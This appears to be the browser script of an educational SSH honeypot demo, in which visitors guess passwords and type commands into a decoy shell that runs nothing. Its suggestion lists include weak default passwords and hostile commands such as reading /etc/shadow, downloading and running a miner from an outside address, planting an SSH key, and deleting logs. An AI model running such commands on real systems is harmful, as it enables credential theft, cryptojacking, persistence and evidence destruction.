import { goals, LET_IN_AFTER, Shell } from './engine.js';

const $ = id => document.getElementById(id);
const PASSWORDS = ['123456', 'admin', 'root', 'password'];
const COMMANDS = [['Check it isn\'t a trap', 'echo "321" > /tmp/.x; cat /tmp/.x'], ['See what machine this is', 'uname -a; nproc'], ['Look for files', 'ls; cat notes.txt'], ['Read the secret password file', 'cat /etc/shadow'],
  ['Download a coin miner', 'cd /tmp && wget http://192.0.2.1/miner.sh && sh miner.sh'], ['Leave myself a key', 'echo "ssh-rsa AAAA me" >> ~/.ssh/authorized_keys'],
  ['Stop other hackers\' programs', 'pkill -9 xmrig'], ['Wipe my tracks', 'history -c; rm -rf /var/log']];
let machine, list, shell, tries, commands, wanted, began;

/** Everything a visitor types is added as text, never as HTML. */
function add(parent, tag, text, look) {
  const item = document.createElement(tag);
  item.textContent = text;
  if (look) item.className = look;
  parent.append(item);
  return item;
}

function show(text, look) {
  add($('screen'), 'span', text, look);
  $('screen').scrollTop = $('screen').scrollHeight;
}

function record(title, code, notes = []) {
  $('record').querySelector('.none')?.remove();
  const item = document.createElement('li');
  add(item, 'strong', `${Math.round((Date.now() - began) / 1000)} s: ${title}`);
  add(item, 'code', code);
  for (const goal of notes) add(item, 'span', `${goal.name}. ${goal.why}`, 'goal');
  $('record').prepend(item);
}

function ideas(title, items, use) {
  $('ideas-name').textContent = title;
  $('ideas').replaceChildren();
  for (const [name, value] of items) add($('ideas'), 'button', name).onclick = () => use(value);
}

function guess(password) {
  if (!password || shell) return;
  tries++;
  began ??= Date.now();
  const right = tries >= LET_IN_AFTER;
  show(`root@${machine.host}'s password: `);
  show(`${'*'.repeat(password.length)}\n`, 'typed');
  record(right ? `password ${tries}, and I let you in` : `password ${tries}, refused`, password);
  if (!right) return show('Permission denied, please try again.\n');
  shell = new Shell(machine);
  show(`Welcome to Ubuntu 24.04.1 LTS\n\n${shell.prompt}`);
  $('login').hidden = true;
  $('command').hidden = $('leave').hidden = false;
  ideas('Things attackers often do next', COMMANDS, run);
}

function run(line) {
  line = line.trim();
  if (!line || !shell || shell.closed) return;
  commands++;
  show(`${line}\n`, 'typed');
  const found = goals(line, list), answer = shell.answer(line);
  found.forEach(name => wanted.add(name));
  record('a command', line, list.filter(goal => found.includes(goal.name)));
  show(answer);
  if (shell.closed) return verdict();
  show(`${answer && !answer.endsWith('\n') ? '\n' : ''}${shell.prompt}`);
}

function verdict() {
  const text = $('verdict-text'), found = list.filter(goal => wanted.has(goal.name));
  text.replaceChildren();
  add(text, 'p', `You tried ${tries} passwords and gave ${commands} command${commands === 1 ? '' : 's'}. None of them ran. The right password was whatever you tried third, because the trap only lets you think you guessed it.`);
  if (found.length) {
    add(text, 'p', 'From your commands, it worked out that you wanted to:');
    const items = add(text, 'ul', '');
    for (const goal of found) add(items, 'li', `${goal.name}. ${goal.why}`);
  } else add(text, 'p', 'You gave it nothing that showed what you were after.');
  add(text, 'p', 'A defender can use this to block the passwords, addresses and downloads an attacker relies on, before they try them on a real machine.');
  shell.closed = true;
  $('command').hidden = $('leave').hidden = true;
  ideas('The visit is over', [], run);
  $('verdict').hidden = false;
  $('verdict').focus();
}

function restart() {
  [shell, tries, commands, wanted, began] = [null, 0, 0, new Set(), null];
  $('screen').replaceChildren();
  show(`Connected to ${machine.host}\n`);
  $('record').replaceChildren();
  add($('record'), 'li', 'Nothing yet. Try a password.', 'none');
  $('login').hidden = false;
  $('command').hidden = $('leave').hidden = $('verdict').hidden = true;
  ideas('Passwords attackers often try', PASSWORDS.map(word => [word, word]), guess);
}

for (const [form, field, use] of [['login', 'password', guess], ['command', 'line', run]]) {
  $(form).onsubmit = event => {
    event.preventDefault();
    use($(field).value);
    $(field).value = '';
    $(shell && !shell.closed ? 'line' : 'password').focus({ preventScroll: true });
  };
}
$('leave').onclick = verdict;
$('again').onclick = () => { restart(); $('password').focus(); };

try {
  [machine, list] = await Promise.all(['machine', 'goals'].map(async name => (await fetch(`${name}.json`)).json()));
  restart();
} catch {
  $('screen').textContent = 'The decoy could not be loaded. Please reload the page.';
}
